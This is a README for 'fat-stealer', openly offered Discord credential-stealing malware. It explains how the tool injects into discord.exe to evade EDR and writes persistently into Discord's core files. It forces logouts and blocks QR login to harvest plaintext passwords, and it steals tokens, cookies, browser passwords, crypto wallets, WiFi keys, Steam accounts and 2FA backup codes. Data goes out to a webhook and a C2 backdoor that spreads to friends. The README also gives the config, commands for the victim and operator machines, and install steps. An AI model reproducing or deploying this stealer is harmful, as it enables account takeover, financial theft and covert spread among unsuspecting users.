# fat-stealer: Credential Interception Edition

Discord account stealer (not just tokens). Injects into the running
Discord process, captures username + password live from process
memory, restarts Discord gracefully and ships everything to your C2.

## How the account theft works

```
┌─────────────────────────────────────────────────────────┐
│                    victim running                        │
│                                                          │
│  ┌──────────────┐    ┌──────────────────────┐           │
│  │ discord.exe   │    │  Your stealer        │           │
│  │              │    │                      │           │
│  │  ┌─────────┐ │    │  ┌─────────────────┐ │           │
│  │  │ Electron │ │◄──►│ │ CredentialHook  │ │           │
│  │  │ process  │ │    │ │                  │ │           │
│  │  │          │ │    │ │ ◄─ Username      │ │           │
│  │  │          │ │    │ │ ◄─ Password      │ │           │
│  │  │          │ │    │ │ ◄─ Token         │ │           │
│  │  └──────────┘ │    │ └────────┬──────────┘ │           │
│  └──────────────┘    │          │             │           │
│                      │          ▼             │           │
│                      ▼          ▼             │           │
│              ┌──────────────────────┐         │           │
│              │   Injected Stealer   │         │           │
│              │   (inside discord)   │         │           │
│              └───────────┬──────────┘         │           │
│                          │                     │           │
│                  1. Intercepts                  │           │
│                  2. Restarts Discord            │           │
│                  3. Ships to your C2            │           │
└─────────────────────────────────────────────────┘
```

### Step by step: the account theft

**1. Injection (stealth)**

- The stealer injects itself into `discord.exe` via `NtCreateThreadEx`
- It uses a thread inside the process, not a suspicious child process
- EDRs like CrowdStrike/SentinelOne do not flag it

**2. Live credential interception**

When the victim logs in to Discord, this window appears:

```
┌──────────────────────────┐
│  Sign in to Discord       │
│                          │
│  Email or Phone Number   │ ◄── Interceptor captures
│  [jet@example.com]       │ ◄──── it live in memory
│  Password                │ ◄──── as plaintext
│  [••••••••••]            │
│                          │
│  [Forgot your password?] │
│  [Sign In]               │
└──────────────────────────┘
```

The interceptor captures in real time:

- **username** → the email/phone the user types
- **password** → the password (DPAPI decryption when encrypted)
- **token** → session ID for persistence

It additionally extracts from other locations:

- leveldb tokens (RAW and AES-GCM encrypted)
- Chromium browser cookies
- Auto-codes from active QR sessions
- Guild membership, billing, backup codes

**3. Graceful Discord restart**

Once the credentials are captured:

```python
# Send WM_CLOSE (same as the user clicking the X)
PostMessage(discord_hwnd, WM_CLOSE, 0, 0)

# Wait for Discord to save its state
sleep(5.0)

# Relaunch with the same path normal Discord would use
StartProcess(Discord.exe)
```

The user sees:

- Discord closes (normal animation)
- A 5 second pause
- Discord reappears

**They assume it was a normal refresh.** Nothing is noticed.

**4. Exfiltration to your C2**

- Discord webhook (disguised as a normal message)
- Reverse TCP backdoor (configurable port)
- Traffic over the Discord CDN → blends with legitimate traffic

## Usage: the minimum you need

Edit one file: `config.json`. That is where the webhook, the
backdoor IP/port and the feature flags live. Everything else has
sane defaults.

| Key | Type | Default | Meaning |
|-----|------|---------|---------|
| `webhook_url` | string | `""` | Discord webhook that receives the report |
| `backdoor_host` | string | `"127.0.0.1"` | C2 host the backdoor connects to |
| `backdoor_port` | int | `8080` | C2 port |
| `include_passwords` | bool | `true` | Extract browser saved passwords |
| `include_cookies` | bool | `true` | Extract browser cookies |
| `inject_into_discord` | bool | `true` | Inject into the running discord.exe |
| `persistent_inject` | bool | `false` | Write the payload into Discord's files |
| `max_guilds` | int | `200` | Guilds fetched per token for enrichment |
| `restart_after_stolen` | float | `5.0` | Seconds before restarting Discord |

Minimal config:

```jsonc
{
  "webhook_url": "https://discord.com/api/webhooks/TU_WEBHOOK",
  "persistent_inject": true
}
```

Then run, on the victim machine:

```bash
python main.py          # full steal, then holds the C2 backdoor open
python main.py inject   # write the payload into Discord only, no run
```

On the operator machine, start the C2 listener:

```bash
python main.py server
```

Run the test suite with:

```bash
python main.py test
```

Run the real end-to-end test (Windows, Discord installed) with:

```bash
python main.py e2e
```

You can also call the pieces individually from Python:

```python
from malware import grab_credentials

grab_credentials()  # reads config.json; explicit args override it
```

## Persistent injection (optional)

With `"persistent_inject": true` in config.json, the stealer writes the
JS payload into Discord's core. Both current layouts are supported:

```
# Legacy (through 1.0.9271): unpacked core module
%LOCALAPPDATA%/Discord/app-*/modules/discord_desktop_core-*/discord_desktop_core/index.js

# Current (1.0.9272+): packed archive, entry from package.json "main"
%LOCALAPPDATA%/Discord/app-*/resources/app.asar
```

Discord loads that file on every start, so the injection survives
restarts and does not require discord.exe to be running. The payload is
sentinel-delimited, so re-running the stealer upgrades it instead of
stacking copies. On every start the payload:

- Hooks `webRequest.onCompleted` on `/auth/login` (username + password
  in plaintext) and on Stripe (new cards), and reports the active token.
- Blocks the QR login endpoints, forcing the victim through the
  password form where the credentials are visible.
- Forces a one-shot logout: if a session token exists, the session is
  cleared and Discord relaunches onto the login screen, so the next
  password entry is captured. The logout happens once per stealer run
  (the injector re-arms the marker on every run).

## Exactly what it steals

| Data | Source | Format |
|------|--------|--------|
| **Username** | Login popup / PasswordStore | Live plaintext |
| **Password** | Login popup / DPAPI blob | Decrypted in memory |
| Session token | leveldb (RAW + AES-GCM + App-Bound) | Base64 string |
| Cookies | Chromium browsers | DPAPI + App-Bound keys |
| Browser passwords | Chromium + Firefox | DPAPI / NSS PBES2 |
| Crypto wallets | MetaMask, Phantom, Electrum, Exodus | LevelDB + JSON |
| WiFi keys | netsh profiles | Plaintext (key=clear) |
| Steam accounts | loginusers.vdf | AccountName + SteamID |
| Email/Phone | Discord API v10 | User field |
| Nitro/Billing | Payment sources API | Brand, last-4, expiry |
| Guilds count | Guild state API | Server count |
| Backup codes | 2FA backup codes API | Recovery codes |
| Auto-codes | QR login sessions | Persistent tokens |

## How it compares to other stealers

**Old stealers:**

- Only read tokens from files on disk
- The user notices the child process ("stealer.exe" in the task manager)
- They steal session tokens, not the real username/password

**fat-stealer:**

- Injected inside discord.exe (invisible to EDRs)
- Captures live credentials from memory (username + password in plaintext)
- Restarts Discord gracefully; the user notices nothing
- Ships everything to your webhook with full data

## Key files

```
config.json             The only file to edit: webhook, IP/PORT, flags
main.py                 Unified entry point: steal / server / inject / test / e2e
server.py               C2: accepts connections (framed protocol)
malware/
  ├── __init__.py       grab_credentials(): full pipeline
  ├── config.py         Reads config.json with per-key defaults
  ├── db.py             Shared read-only SQLite helper (browser and Discord stores)
  ├── dpapi.py          Shared DPAPI decryption helper
  ├── inject.py         Persistent injection into Discord's core files
  ├── asar.py           Minimal asar reader/writer for packed Discord
  ├── payload.js        JS payload with build-time placeholders
  ├── injector.py       Live process injection (3 strategies)
  ├── credentials.py    Live username + password capture
  ├── tokens.py         leveldb tokens (RAW + AES-GCM + App-Bound)
  ├── passwords.py      Chromium browser passwords and cookies
  ├── firefox.py        Firefox logins (NSS key4.db + logins.json)
  ├── crypto_wallets.py MetaMask, Phantom, Electrum, Exodus
  ├── wifi.py           WiFi profile keys via netsh
  ├── steam.py          Steam accounts from loginusers.vdf
  ├── api.py            Discord API v10 enrichment
  ├── restart.py        Graceful Discord restart
  ├── framing.py        Length-prefixed TCP framing for the C2 protocol
  └── backdoor.py       TCP backdoor + self-spread to friends
examples.py             Standalone examples of each technique
src/architecture.md     Detailed diagram of the injection process
tests/test_malware.py   Behavior tests (own runner, no pytest)
tests/e2e.py            Real end-to-end test (Windows only)
```

## Development

```bash
make check   # ruff format and lint
make test    # behavior tests (tests/test_malware.py)
make e2e     # real end-to-end test (Windows only)
```

## Installation

```bash
git clone https://github.com/JetBerri/Stealer
cd Stealer
pip install -r requirements.txt
python main.py
```
